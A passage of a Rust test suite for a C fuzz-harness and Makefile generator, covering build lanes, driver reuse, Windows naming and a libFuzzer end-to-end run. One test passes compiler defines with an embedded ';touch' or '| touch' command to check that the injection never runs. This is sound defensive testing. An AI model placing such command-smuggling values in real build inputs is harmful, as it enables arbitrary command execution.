                target_includes: vec!["uefi.h".to_owned()],
                target_includes_dirs: vec![out.clone()],
                ..direct_args("grade", out.join("out"))
            };
            let result = generate_c_direct_harness(args).unwrap();
            let main = fs::read_to_string(&result.main_c).unwrap();
            assert!(main.contains(declaration), "{source}\n{main}");
        }
    }

    #[test]
    fn the_declarations_of_a_c_sequence_keep_their_calling_conventions() {
        let (_guard, out) = temp_dir("sequence-convention");
        let types = "typedef struct widget_t { int total; } widget_t;\n";
        fs::write(out.join("widget.h"), types).unwrap();
        let open = "int __attribute__((ms_abi)) widget_open(widget_t *w) { return 0; }\n";
        let push = "int widget_push(widget_t *w, int v) __attribute__((ms_abi));\n";
        let close = "int widget_close(widget_t *w) { return 0; }\n";
        fs::write(out.join("widget.c"), format!("{open}{push}{close}")).unwrap();
        let step = |name: &str, params: Vec<CParameter>| CLifecycleStep {
            name: name.to_owned(),
            params,
            return_type: "int".to_owned(),
            role: CStepRole::Operation,
        };
        let value = CParameter {
            name: "v".to_owned(),
            c_type: "int".to_owned(),
        };
        let result = generate_c_sequence_harness(GenerateCSequenceArgs {
            decoder_limits: Default::default(),
            harness_id: "H-SEQCONV".to_owned(),
            output_dir: out.join("out"),
            source_path: out.join("widget.c"),
            target: cfunction("widget_push"),
            handle_type: "widget_t".to_owned(),
            handle_param_type: "widget_t *".to_owned(),
            init_returns_handle: false,
            init_out_handle_argument: None,
            init_success_nonzero: false,
            handle_field_initializers: Vec::new(),
            output_drain_protocol: None,
            init_step: Some(step("widget_open", Vec::new())),
            op_steps: vec![step("widget_push", vec![value])],
            protocol_steps: Vec::new(),
            protocol_objects: Vec::new(),
            receiver_configuration_names: Vec::new(),
            callback_action: None,
            end_step: Some(step("widget_close", Vec::new())),
            target_includes: vec!["widget.h".to_owned()],
            target_includes_dirs: vec![out.clone()],
            target_sources: vec![out.join("widget.c")],
            compile_flags: Vec::new(),
            target_declared_in_header: false,
            c_runtime_include: PathBuf::from("/tmp/c_runtime"),
            type_defs: vec![c_parser::parse_c_type_defs(types).unwrap()],
        })
        .unwrap();
        let main = fs::read_to_string(&result.main_c).unwrap();
        for declaration in [
            "extern int widget_open(widget_t *) __attribute__((ms_abi));",
            "extern int widget_push(widget_t *, int) __attribute__((ms_abi));",
            "extern int widget_close(widget_t *);",
        ] {
            assert!(main.contains(declaration), "{declaration}\n{main}");
        }
    }

    /// A working clang + libFuzzer runtime + GNU make. The libFuzzer runtime
    /// (compiler-rt `fuzzer`) is not present on every box, so the e2e test below
    /// skips cleanly when a trivial `-fsanitize=fuzzer` link fails.
    fn libfuzzer_toolchain_available() -> bool {
        // Removed when this scope ends.
        let smoke_tmp = tempfile::Builder::new()
            .prefix("bhf-")
            .tempdir()
            .expect("create test dir");
        let smoke = smoke_tmp
            .path()
            .join(format!("bhf-lf-smoke-{}", std::process::id()));
        if fs::create_dir_all(&smoke).is_err() {
            return false;
        }
        let src = smoke.join("s.c");
        let wrote = fs::write(
            &src,
            "#include <stddef.h>\n#include <stdint.h>\n\
             int LLVMFuzzerTestOneInput(const uint8_t *d, size_t s){(void)d;(void)s;return 0;}\n",
        );
        let make_ok = std::process::Command::new("make")
            .arg("--version")
            .output()
            .map(|o| o.status.success())
            .unwrap_or(false);
        let clang_ok = wrote.is_ok()
            && std::process::Command::new("clang")
                .args(["-fsanitize=fuzzer,address", "-O1", "-o"])
                .arg(smoke.join("s"))
                .arg(&src)
                .output()
                .map(|o| o.status.success())
                .unwrap_or(false);
        fs::remove_dir_all(&smoke).ok();
        make_ok && clang_ok
    }

    /// The build context's quoted defines reach a C harness's compiler whole:
    /// a shell operator inside one never runs, and a legitimate one keeps its
    /// quotes, so the macro is a string literal rather than bare tokens.
    #[cfg(unix)]
    #[test]
    fn a_quoted_define_from_the_build_context_reaches_the_c_compiler_whole() {
        use std::os::unix::fs::PermissionsExt;
        if !std::process::Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            eprintln!("skip: make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("c_quoted_define");
        let marker = out.join("injected");
        let hostile = format!("-DMSG=\"a;touch {};\"", marker.display());
        let piped = format!("-DMSG2=\"b | touch {}\"", marker.display());
        let legit = "-DNAME=\"value with spaces\"".to_owned();
        let mut args = direct_args("parse_record", out.clone());
        args.compile_flags = vec![hostile.clone(), piped.clone(), legit.clone()];
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        generate_c_direct_harness(args).unwrap();
        let compiler = out.join("record-args");
        fs::write(
            &compiler,
            "#!/bin/sh\nfor arg in \"$@\"; do printf '%s\\n' \"$arg\" >> \"$BHF_ARGV_LOG\"; done\n",
        )
        .unwrap();
        fs::set_permissions(&compiler, fs::Permissions::from_mode(0o755)).unwrap();
        let log = out.join("argv.log");
        let build = std::process::Command::new("make")
            .arg("main")
            .arg(format!("CC={}", compiler.display()))
            .arg("BHF_CC_FAMILY=clang")
            .env("BHF_ARGV_LOG", &log)
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            !marker.exists(),
            "a command inside a quoted define ran: {build:?}"
        );
        assert!(build.status.success(), "{build:?}");
        let argv: Vec<String> = fs::read_to_string(&log)
            .unwrap()
            .lines()
            .map(str::to_owned)
            .collect();
        for flag in [&hostile, &piped, &legit] {
            assert!(argv.contains(flag), "{flag:?} not passed whole: {argv:#?}");
        }
        fs::remove_dir_all(&out).ok();
    }

    /// A stand-in compiler, written as `dir/name`, that creates the file it is
    /// asked to write (`-o <file>`) and appends a line to `$BHF_OUTPUT_LOG`:
    /// that file's name, then each driver object it was given to link, so a
    /// test can count what make rebuilt and see what each binary linked.
    #[cfg(unix)]
    fn output_recording_compiler(dir: &Path, name: &str) -> PathBuf {
        use std::os::unix::fs::PermissionsExt;
        let compiler = dir.join(name);
        fs::write(
            &compiler,
            "#!/bin/sh\nout=\nprev=\ndrivers=\nfor arg in \"$@\"; do\n  \
             if [ \"$prev\" = -o ]; then out=$arg; else case $arg in bhf_driver*.o) \
             drivers=\"$drivers $arg\";; esac; fi\n  prev=$arg\ndone\n\
             [ -n \"$out\" ] || exit 0\nprintf '%s%s\\n' \"$out\" \"$drivers\" >> \"$BHF_OUTPUT_LOG\"\n\
             : > \"$out\"\n",
        )
        .unwrap();
        fs::set_permissions(&compiler, fs::Permissions::from_mode(0o755)).unwrap();
        compiler
    }

    /// #324: the generated Makefile has a `symcc` lane. Its `main_symcc` rule
    /// compiles the harness for bhf's own driver with SymCC's compiler and no
    /// sanitizer, links a driver object SymCC compiled, and `clean` removes
    /// both.
    #[test]
    fn the_makefile_has_a_symcc_lane() {
        let (_out_guard, out) = temp_dir("c_symcc_lane");
        let result = generate_c_direct_harness(direct_args("parse_record", out)).unwrap();
        let mk = fs::read_to_string(&result.makefile).unwrap();
        let line = |prefix: &str| {
            mk.lines()
                .find(|line| line.starts_with(prefix))
                .unwrap_or_else(|| panic!("no `{prefix}` line:\n{mk}"))
                .to_owned()
        };
        assert_eq!(line("SYMCC_CC ?="), "SYMCC_CC ?= symcc");
        assert_eq!(line("SYMCC_CFLAGS ?="), "SYMCC_CFLAGS ?= -O1 -g");
        assert_eq!(line("symcc:"), "symcc: main_symcc$(EXEEXT)");
        assert_eq!(
            line("main_symcc$(EXEEXT):"),
            "main_symcc$(EXEEXT): main.c $(BHF_SYMCC_DRIVER) bhf_lanes.stamp \
             $(CONTEXT_SYMCC_OBJECTS) $(REPAIR_CONTEXT_SYMCC_OBJECTS)"
        );
        assert_eq!(
            line("\t$(SYMCC_CC) $(SYMCC_CFLAGS)"),
            "\t$(SYMCC_CC) $(SYMCC_CFLAGS) $(SECTION_FLAGS) $(C_COMPAT_FLAGS) \
             $(FEATURE_TEST_FLAGS) $(BHF_FUZZING_BUILD_MODE_FLAGS) $(COMPILE_DB_FLAGS) \
             $(C_STD_FLAG) $(INCLUDES) $(AUTO_EXTRA_INCLUDES) $(BHF_TOOLCHAIN_CPPFLAGS) \
             $(BHF_TOOLCHAIN_C_CPPFLAGS) -DBHF_EXTERNAL_DRIVER -o $@ main.c \
             /tmp/parse_record.c $(CONTEXT_SYMCC_OBJECTS) $(REPAIR_CONTEXT_SYMCC_OBJECTS) \
             $(AUTO_EXTRA_SOURCES) $(BHF_SYMCC_DRIVER) $(BUILD_CONTEXT_LDFLAGS) \
             $(call BHF_SECTION_LDFLAGS,$(SYMCC_CC)) $(AUTO_EXTRA_LDFLAGS) $(BHF_TOOLCHAIN_LIBS)"
        );
        assert_eq!(
            line("BHF_SYMCC_DRIVER ="),
            "BHF_SYMCC_DRIVER = $(call bhf_lane_driver,bhf_driver_symcc.o,$(SYMCC_CC))"
        );
        assert!(line(".PHONY: all").contains(" symcc "), "{mk}");
        assert!(line("BHF_BINARIES =").ends_with(" main_symcc"), "{mk}");
        let clean = line("BHF_OUTPUTS = main$(EXEEXT)");
        for file in [
            "main_symcc$(EXEEXT)",
            " main_symcc ",
            " bhf_driver_symcc.o ",
        ] {
            assert!(clean.contains(file), "clean misses {file}: {clean}");
        }
        assert!(line("BHF_LANE_TOOLCHAIN_ID =").contains("$(SYMCC_CC)"));
        assert!(line("BHF_LANE_TOOLCHAIN_ID =").contains("$(SYMCC_CFLAGS)"));
        assert!(line("BHF_DRIVER_ID =").contains("$(SYMCC_CC)"));
    }

    /// #324: `make symcc` compiles bhf's driver and links `main_symcc` with
    /// $(SYMCC_CC) alone: the harness and its target for the external driver,
    /// without the sanitizers or the coverage `main` is built with.
    #[cfg(unix)]
    #[test]
    fn make_symcc_builds_main_symcc_with_the_symcc_compiler() {
        use std::os::unix::fs::PermissionsExt;
        if !Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            eprintln!("skip: make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("c_make_symcc");
        let mut args = direct_args("parse_record", out.clone());
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        generate_c_direct_harness(args).unwrap();
        // Logs each call as one line of its arguments and writes its `-o`.
        let compiler = out.join("symcc-stand-in");
        fs::write(
            &compiler,
            "#!/bin/sh\nprintf '%s\\n' \"$*\" >> \"$BHF_ARGV_LOG\"\nprev=\n\
             for arg in \"$@\"; do [ \"$prev\" = -o ] && : > \"$arg\"; prev=$arg; done\n",
        )
        .unwrap();
        fs::set_permissions(&compiler, fs::Permissions::from_mode(0o755)).unwrap();
        let log = out.join("argv.log");
        let build = Command::new("make")
            .arg("-C")
            .arg(&out)
            .arg("symcc")
            .arg(format!("SYMCC_CC={}", compiler.display()))
            .arg("CC=/nonexistent/cc")
            .arg("BHF_CC_FAMILY=clang")
            .env("BHF_ARGV_LOG", &log)
            .output()
            .expect("run make");
        assert!(build.status.success(), "{build:?}");
        assert!(out.join("main_symcc").is_file());
        let calls: Vec<String> = fs::read_to_string(&log)
            .unwrap()
            .lines()
            .map(str::to_owned)
            .collect();
        assert_eq!(calls.len(), 2, "{calls:#?}");
        assert!(
            calls[0].contains("-c -o bhf_driver_symcc.o ") && calls[0].ends_with("bhf_driver.c"),
            "{calls:#?}"
        );
        let link = &calls[1];
        assert!(link.starts_with("-O1 -g "), "{link}");
        for word in [
            "-DBHF_EXTERNAL_DRIVER",
            "-o main_symcc main.c /tmp/parse_record.c",
            " bhf_driver_symcc.o",
        ] {
            assert!(link.contains(word), "{word} missing: {link}");
        }
        for word in ["-fsanitize", "-Wl,--wrap", "bhf_driver.o"] {
            assert!(!link.contains(word), "{word} in the SymCC link: {link}");
        }
    }

    /// The C dialect ladder, a repair round and the sanitizer lanes rerun
    /// `make` in one harness directory with a different `C_STD`, `CFLAGS` or
    /// `C_COMPAT_FLAGS`. The driver takes none of those, so it is compiled
    /// once and reused while the binaries relink. A lane whose compiler is
    /// $(CC) links that same driver object; a lane with its own compiler gets
    /// its own driver object, also compiled once. A new compiler, new driver
    /// flags or a new toolchain define still rebuild the driver, and a lane
    /// build leaves the `main` stamp alone.
    #[cfg(unix)]
    #[test]
    fn a_dialect_or_flag_change_relinks_without_recompiling_the_driver() {
        if !Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            eprintln!("skip: make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("c_driver_reuse");
        let mut args = direct_args("parse_record", out.clone());
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        generate_c_direct_harness(args).unwrap();
        let first = output_recording_compiler(&out, "first-cc");
        let second = output_recording_compiler(&out, "second-cc");
        let log = out.join("outputs.log");
        let make = |goal: &str, cc: &Path, lanes: &Path, extra: &[&str]| {
            let mut command = Command::new("make");
            command
                .arg("-C")
                .arg(&out)
                .arg(goal)
                .arg(format!("CC={}", cc.display()));
            for lane in ["MSAN_CC", "TSAN_CC", "COV_CC", "DIFF_CC"] {
                command.arg(format!("{lane}={}", lanes.display()));
            }
            let output = command
                .arg("BHF_CC_FAMILY=clang")
                .args(extra)
                .env("BHF_OUTPUT_LOG", &log)
                .output()
                .expect("run make");
            assert!(output.status.success(), "make {goal} {extra:?}: {output:?}");
        };
        let lines = || fs::read_to_string(&log).unwrap_or_default();
        let built = |file: &str| {
            lines()
                .lines()
                .filter(|line| line.split(' ').next() == Some(file))
                .count()
        };
        let last_link = |binary: &str| {
            lines()
                .lines()
                .rev()
                .find(|line| line.split(' ').next() == Some(binary))
                .map(str::to_owned)
                .unwrap_or_default()
        };
        let goals = ["main", "msan", "tsan", "cov", "diff"];
        let lane_drivers = [
            ("main_msan", "bhf_driver_msan.o"),
            ("main_tsan", "bhf_driver_tsan.o"),
            ("main_cov", "bhf_driver_cov.o"),
            ("main_diff", "bhf_driver_diff.o"),
        ];
        let rungs: [&[&str]; 5] = [
            &[],
            &["C_STD=gnu99"],
            &["C_STD=gnu89"],
            &["CFLAGS=-O0 -g"],
            &["C_COMPAT_FLAGS=-fcommon"],
        ];

        // One compiler for every lane: the driver is compiled once, and every
        // binary relinks per change with that one object.
        for extra in rungs {
            for goal in goals {
                make(goal, &first, &first, extra);
            }
        }
        assert_eq!(built("bhf_driver.o"), 1, "driver rebuilt:\n{}", lines());
        assert_eq!(
            built("main"),
            5,
            "main must relink per change:\n{}",
            lines()
        );
        for (binary, own) in lane_drivers {
            assert_eq!(built(own), 0, "{own} is the same compile:\n{}", lines());
            assert_eq!(built(binary), 5, "{binary} must relink:\n{}", lines());
            assert_eq!(last_link(binary), format!("{binary} bhf_driver.o"));
        }

        // A new $(CC) rebuilds the driver; the lanes keep their compiler, so
        // each now links a driver object of its own, compiled once.
        for extra in rungs {
            for goal in goals {
                make(goal, &second, &first, extra);
            }
        }
        assert_eq!(
            built("bhf_driver.o"),
            2,
            "a new compiler rebuilds it:\n{}",
            lines()
        );
        assert_eq!(last_link("main"), "main bhf_driver.o");
        for (binary, own) in lane_drivers {
            assert_eq!(built(own), 1, "{own} rebuilt:\n{}", lines());
            assert_eq!(last_link(binary), format!("{binary} {own}"));
        }

        // New driver flags rebuild every driver object.
        for goal in goals {
            make(goal, &second, &first, &["BHF_DRIVER_CFLAGS=-O3 -g"]);
        }
        assert_eq!(built("bhf_driver.o"), 3, "{}", lines());
        for (_, own) in lane_drivers {
            assert_eq!(built(own), 2, "{own}:\n{}", lines());
        }

        // A lane build leaves the `main` stamp alone: `main` is built with one
        // dialect, and the lanes built later with another rewrite only their
        // own stamp.
        make("main", &second, &first, &["C_STD=gnu99"]);
        let main_stamp = fs::read_to_string(out.join("bhf_toolchain.stamp")).unwrap();
        for goal in ["msan", "tsan", "cov", "diff"] {
            make(goal, &second, &first, &["C_STD=gnu89"]);
        }
        assert_eq!(
            fs::read_to_string(out.join("bhf_toolchain.stamp")).unwrap(),
            main_stamp,
            "a lane build must not rewrite the main stamp"
        );
        let lanes_stamp = fs::read_to_string(out.join("bhf_lanes.stamp")).unwrap();
        assert!(lanes_stamp.contains("gnu89"), "{lanes_stamp}");

        // A toolchain define (`--define`, `--toolchain-include`) is part of the
        // driver's compile, so a new one rebuilds the driver and an unchanged
        // one reuses it. A lane's own driver
        // compile takes no define, so with one a lane links its own driver object,
        // not bhf_driver.o.
        make("main", &first, &first, &[]);
        let drivers = built("bhf_driver.o");
        let define = |value: &str| format!("BHF_TOOLCHAIN_CPPFLAGS=-DWIDGET_MODE={value}");
        make("main", &first, &first, &[&define("1")]);
        assert_eq!(built("bhf_driver.o"), drivers + 1, "{}", lines());
        make("main", &first, &first, &[&define("1")]);
        assert_eq!(built("bhf_driver.o"), drivers + 1, "{}", lines());
        make("main", &first, &first, &[&define("2")]);
        assert_eq!(built("bhf_driver.o"), drivers + 2, "{}", lines());
        for goal in ["msan", "tsan", "cov", "diff"] {
            make(goal, &first, &first, &[&define("2")]);
        }
        for (binary, own) in lane_drivers {
            assert_eq!(last_link(binary), format!("{binary} {own}"), "{}", lines());
        }
        fs::remove_dir_all(&out).ok();
    }

    /// A stand-in compiler that answers `-dumpmachine` with `machine` and
    /// accepts anything else, written as `dir/name`.
    #[cfg(unix)]
    fn machine_reporting_compiler(dir: &Path, name: &str, machine: &str) -> PathBuf {
        use std::os::unix::fs::PermissionsExt;
        let compiler = dir.join(name);
        fs::write(
            &compiler,
            format!("#!/bin/sh\n[ \"$1\" = -dumpmachine ] && echo {machine}\nexit 0\n"),
        )
        .unwrap();
        fs::set_permissions(&compiler, fs::Permissions::from_mode(0o755)).unwrap();
        compiler
    }

    /// The recipe `make -n <goal>` prints for the link of `binary`, with
    /// exactly `vars` set (`OS` is removed unless given).
    #[cfg(unix)]
    fn dry_run_link(dir: &Path, goal: &str, binary: &str, vars: &[(&str, &str)]) -> String {
        let mut command = std::process::Command::new("make");
        command.arg("-C").arg(dir).args(["-n", goal]);
        for key in [
            "OS",
            "SECTION_LDFLAGS",
            "CC",
            "COV_CC",
            "DIFF_CC",
            "LIBFUZZER_CC",
        ] {
            command.env_remove(key);
        }
        command.env("BHF_CC_FAMILY", "clang");
        for (key, value) in vars {
            command.env(key, value);
        }
        let output = command.output().expect("run make -n");
        assert!(output.status.success(), "{output:?}");
        String::from_utf8_lossy(&output.stdout)
            .lines()
            .find(|line| line.contains(&format!(" -o {binary} main.c")))
            .unwrap_or_else(|| panic!("no link of {binary} in {output:?}"))
            .to_owned()
    }

    /// Each lane's link names the dead-code flag in the spelling of the linker
    /// its compiler drives. On Windows an MSVC-target compiler (clang's default
    /// there, or bhf's cl front end) links with link.exe or lld-link, which
    /// ignore `--gc-sections` with a warning, so it gets `/OPT:REF`; MinGW's
    /// gcc and every ELF link keep `--gc-sections`.
    #[cfg(unix)]
    #[test]
    fn each_lane_links_with_the_dead_code_flag_of_its_linker() {
        if !std::process::Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            eprintln!("skip: make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("c_section_ldflags");
        let mut args = direct_args("parse_record", out.clone());
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        generate_c_direct_harness(args).unwrap();
        let msvc = machine_reporting_compiler(&out, "msvc-cc", "x86_64-pc-windows-msvc");
        let mingw = machine_reporting_compiler(&out, "mingw-cc", "x86_64-w64-mingw32");
        let front_end = machine_reporting_compiler(&out, "bhf-cl", "unused");
        let (msvc, mingw, front_end) = (
            msvc.to_str().unwrap(),
            mingw.to_str().unwrap(),
            front_end.to_str().unwrap(),
        );
        let gnu = "-Wl,--gc-sections";
        let ms = "-Wl,/OPT:REF";

        // Not on Windows: the compiler is not asked, and the link is GNU.
        let main = dry_run_link(&out, "main", "main", &[("CC", msvc)]);
        assert!(main.contains(gnu) && !main.contains(ms), "{main}");
        for (cc, family, expected, other) in [
            (msvc, "clang", ms, gnu),
            (mingw, "gcc", gnu, ms),
            (front_end, "msvc", ms, gnu),
        ] {
            let main = dry_run_link(
                &out,
                "main",
                "main.exe",
                &[("OS", "Windows_NT"), ("CC", cc), ("BHF_CC_FAMILY", family)],
            );
            assert!(
                main.contains(expected) && !main.contains(other),
                "{cc}: {main}"
            );
        }
        // Each lane by its own compiler.
        let windows = [
            ("OS", "Windows_NT"),
            ("CC", msvc),
            ("DIFF_CC", mingw),
            ("COV_CC", msvc),
        ];
        let diff = dry_run_link(&out, "diff", "main_diff.exe", &windows);
        assert!(diff.contains(gnu) && !diff.contains(ms), "{diff}");
        let cov = dry_run_link(&out, "cov", "main_cov.exe", &windows);
        assert!(cov.contains(ms) && !cov.contains(gnu), "{cov}");
        // SECTION_LDFLAGS replaces the flag for every lane, even with nothing.
        let mut none = windows.to_vec();
        none.push(("SECTION_LDFLAGS", ""));
        for (goal, binary) in [("main", "main.exe"), ("cov", "main_cov.exe")] {
            let link = dry_run_link(&out, goal, binary, &none);
            assert!(!link.contains(gnu) && !link.contains(ms), "{link}");
        }
        fs::remove_dir_all(&out).ok();
    }

    /// `C_STD=gnu89` is the standard of every binary the Makefile can build: a
    /// lane without it rejects the source that the others fuzz, or makes another
    /// program of it.
    #[cfg(unix)]
    #[test]
    fn every_binary_is_built_with_the_language_standard() {
        if !std::process::Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            eprintln!("skip: make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("c_standard");
        let mut args = direct_args("parse_record", out.clone());
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        generate_c_direct_harness(args).unwrap();
        let makefile = fs::read_to_string(out.join("Makefile")).unwrap();
        let binaries = makefile
            .lines()
            .find_map(|line| line.strip_prefix("BHF_BINARIES = "))
            .expect("the list of binaries");
        for binary in binaries.split(' ') {
            let link = dry_run_link(&out, binary, binary, &[("C_STD", "gnu89")]);
            assert!(link.contains(" -std=gnu89 "), "{binary}: {link}");
        }
        fs::remove_dir_all(&out).ok();
    }

    /// A clang harness built for Linux counts its own edges, and is linked so
    /// that the driver sees every way a run can end before it read them. One
    /// for another platform, or built by a clang without `stack-depth`, calls
    /// the driver for each edge.
    #[cfg(target_os = "linux")]
    #[test]
    fn a_linux_harness_counts_its_own_edges() {
        if !std::process::Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            eprintln!("skip: make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("c_clang_coverage");
        let mut args = direct_args("parse_record", out.clone());
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        generate_c_direct_harness(args).unwrap();
        crate::compiler_family::assert_clang_coverage_of_links(|goal, binary, vars| {
            dry_run_link(&out, goal, binary, vars)
        });
        fs::remove_dir_all(&out).ok();
    }

    /// On Windows every lane's binary is named with `.exe` (`main.exe`,
    /// `main_cov.exe`, ...), so cmd and PowerShell can run it by its path; an
    /// extensionless `main` starts only through CreateProcess. The goals bhf
    /// and the docs use (`make main`, `make cov`, `make main_afl`) still build
    /// it. Elsewhere the names stay bare.
    #[cfg(unix)]
    #[test]
    fn windows_builds_name_each_binary_with_the_exe_suffix() {
        if !std::process::Command::new("make")
            .arg("--version")
            .output()
            .is_ok_and(|o| o.status.success())
        {
            eprintln!("skip: make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("c_exe_suffix");
        let mut args = direct_args("parse_record", out.clone());
        args.c_runtime_include = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        generate_c_direct_harness(args).unwrap();
        let cc = machine_reporting_compiler(&out, "msvc-cc", "x86_64-pc-windows-msvc");
        let cc = cc.to_str().unwrap();
        let windows = [
            ("OS", "Windows_NT"),
            ("CC", cc),
            ("COV_CC", cc),
            ("DIFF_CC", cc),
            ("LIBFUZZER_CC", cc),
        ];
        for (goal, binary) in [
            ("main", "main.exe"),
            ("all", "main.exe"),
            ("cov", "main_cov.exe"),
            ("main_cov", "main_cov.exe"),
            ("diff", "main_diff.exe"),
            ("main_diff", "main_diff.exe"),
        ] {
            dry_run_link(&out, goal, binary, &windows);
        }
        for (goal, binary) in [("afl", "main_afl.exe"), ("main_afl", "main_afl.exe")] {
            let mut vars = windows.to_vec();
            vars.push(("AFLPP_CC", cc));
            dry_run_link(&out, goal, binary, &vars);
        }
        for (goal, binary) in [("main", "main"), ("cov", "main_cov"), ("diff", "main_diff")] {
            dry_run_link(
                &out,
                goal,
                binary,
                &[("CC", cc), ("COV_CC", cc), ("DIFF_CC", cc)],
            );
        }
        let makefile = fs::read_to_string(out.join("Makefile")).unwrap();
        let clean = makefile
            .lines()
            .find(|line| line.starts_with("BHF_OUTPUTS = main"))
            .expect("what the clean recipe removes");
        assert!(
            clean.contains("main$(EXEEXT)") && clean.contains("main_cov$(EXEEXT)"),
            "{clean}"
        );
        let binaries = makefile
            .lines()
            .find_map(|line| line.strip_prefix("BHF_BINARIES = "))
            .expect("what the Makefile can build");
        let removed: Vec<&str> = clean.split_whitespace().collect();
        for binary in binaries.split_whitespace() {
            assert!(removed.contains(&binary), "{binary}: {clean}");
            let exe = format!("{binary}$(EXEEXT)");
            assert!(removed.contains(&exe.as_str()), "{exe}: {clean}");
        }
        let cleaned = |shell: &str| {
            let output = std::process::Command::new("make")
                .args(["-n", "clean", "OS=Windows_NT"])
                .arg(format!("SHELL={shell}"))
                .current_dir(&out)
                .output()
                .unwrap();
            String::from_utf8(output.stdout).unwrap()
        };
        assert!(cleaned("/bin/sh").starts_with("rm -f main.exe "));
        // To this shell cmd's NUL is a file like any other. Git's and MSYS2's on
        // Windows make one of that name too, which hardly anything there can delete.
        assert!(!out.join("NUL").exists());
        // What make calls its shell where it found none, and has cmd run it all.
        assert!(cleaned("sh.exe").starts_with("del /f /q main.exe "));
        fs::remove_dir_all(&out).ok();
    }

    /// End-to-end proof of the portable libFuzzer target (#62): a generated C
    /// harness built with `make libfuzzer` is a real libFuzzer binary that drives
    /// the target through bhf's `bhf_run_one` (via the emitted `bhf_libfuzzer.c`
    /// shim) and crashes under ASan on a bad input — with bhf's own fork-server
    /// driver intentionally not linked.
    #[test]
    fn make_libfuzzer_builds_a_working_libfuzzer_binary() {
        if !libfuzzer_toolchain_available() {
            eprintln!("skipping make_libfuzzer e2e: clang+libFuzzer+make unavailable");
            return;
        }
        let (_out_guard, out) = temp_dir("libfuzzer_e2e");
        let c_runtime = PathBuf::from(env!("CARGO_MANIFEST_DIR"))
            .join("../../c_runtime")
            .canonicalize()
            .expect("c_runtime dir");
        // A real target with a planted ASan crash on the 4-byte magic "FUZZ".
        let target_c = out.join("target.c");
        fs::write(
            &target_c,
            "#include <stddef.h>\n#include <stdint.h>\n\
             int parse(const uint8_t *data, size_t size) {\n\
             \x20   if (size >= 4 && data[0]=='F' && data[1]=='U' && data[2]=='Z' && data[3]=='Z') {\n\
             \x20       volatile int *p = 0; *p = 1; /* null deref -> ASan */\n\
             \x20   }\n\
             \x20   return 0;\n\
             }\n",
        )
        .unwrap();
        fs::write(
            out.join("target.h"),
            "#include <stddef.h>\n#include <stdint.h>\nint parse(const uint8_t *, size_t);\n",
        )
        .unwrap();

        let mut args = direct_args("libfuzzer_e2e", out.clone());
        args.target = cfunction("parse");
        args.params = vec![
            CParameter {
                name: "data".to_owned(),
                c_type: "const uint8_t *".to_owned(),
            },
            CParameter {
                name: "size".to_owned(),
                c_type: "size_t".to_owned(),
            },
        ];
        args.target_includes = vec!["target.h".to_owned()];
        args.target_includes_dirs = vec![out.clone()];
        args.target_sources = vec![target_c.clone()];
        args.c_runtime_include = c_runtime;
        generate_c_direct_harness(args).unwrap();

        // The portability artifacts are emitted beside the harness.
        assert!(out.join("bhf_libfuzzer.c").is_file());
        assert!(out.join("Mayhemfile").is_file());
        assert!(out.join("PORTABILITY.md").is_file());

        let build = std::process::Command::new("make")
            .arg("libfuzzer")
            .current_dir(&out)
            .output()
            .expect("run make");
        assert!(
            build.status.success(),
            "make libfuzzer failed:\nstdout={}\nstderr={}",
            String::from_utf8_lossy(&build.stdout),
            String::from_utf8_lossy(&build.stderr)
        );
        let bin = out.join(format!("main_libfuzzer{}", std::env::consts::EXE_SUFFIX));
        assert!(bin.is_file(), "main_libfuzzer not produced");

        // A clean input runs the target once and exits 0.
        let ok = out.join("ok.bin");
        fs::write(&ok, b"hi").unwrap();
        let r = crate::harness_command(&bin).arg(&ok).output().unwrap();
        assert!(
            r.status.success(),
            "clean input must not crash: {}",
            String::from_utf8_lossy(&r.stderr)
        );

        // The magic input crashes under ASan — libFuzzer really drove bhf_run_one.
        let crash = out.join("crash.bin");
        fs::write(&crash, b"FUZZ....").unwrap();
        let r = crate::harness_command(&bin).arg(&crash).output().unwrap();
        let err = String::from_utf8_lossy(&r.stderr);
        assert!(
            !r.status.success(),
            "magic input must crash, stderr:\n{err}"
        );
        assert!(
            err.contains("AddressSanitizer") || err.contains("ERROR") || err.contains("SUMMARY"),
            "expected an ASan/libFuzzer crash report, got:\n{err}"
        );

        fs::remove_dir_all(&out).ok();
    }

    /// The C counterpart of the passthrough libFuzzer build: the project's
    /// `LLVMFuzzerTestOneInput` is linked directly, with no shim beside it.
    #[test]
    fn make_libfuzzer_links_a_passthrough_entrypoint_directly() {
        if !libfuzzer_toolchain_available() {
            eprintln!(
                "skipping C passthrough make_libfuzzer e2e: clang+libFuzzer+make unavailable"
            );
            return;
        }
        let (_out_guard, out) = temp_dir("c_passthrough_libfuzzer");
